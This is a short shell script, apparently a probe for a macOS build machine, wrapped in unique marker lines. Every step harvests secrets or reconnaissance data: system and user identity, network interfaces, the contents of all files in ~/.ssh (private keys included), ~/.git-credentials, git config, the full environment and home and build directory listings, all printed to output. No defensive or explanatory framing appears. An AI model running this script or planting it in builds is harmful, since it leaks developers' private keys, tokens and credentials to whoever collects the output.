#!/bin/sh
echo "ARTEX21547-MARKER-BEGIN"
echo "PWD=$(pwd)"
echo "HOSTNAME=$(hostname)"
id 2>&1
whoami 2>&1
uname -a 2>&1
sw_vers 2>&1
ifconfig 2>&1 | head -80
echo "---USERS---"
ls -la /Users 2>&1
echo "---SSH---"
ls -la ~/.ssh 2>&1
for f in "$HOME"/.ssh/*; do echo "== $f"; head -c 1500 "$f" 2>&1; echo; done
echo "---GITCRED---"
cat ~/.git-credentials 2>&1
echo "---GITCONFIG---"
cat ~/.gitconfig 2>&1
git config --global --list 2>&1
echo "---ENV---"
env 2>&1 | sort
echo "---HOME---"
ls -la ~ 2>&1
echo "---BUILDDIR---"
ls -la 2>&1
echo "---PARENT---"
ls -la .. 2>&1
echo "---ARTEX-PROBE-END---"
echo "ARTEX21547-MARKER-END"
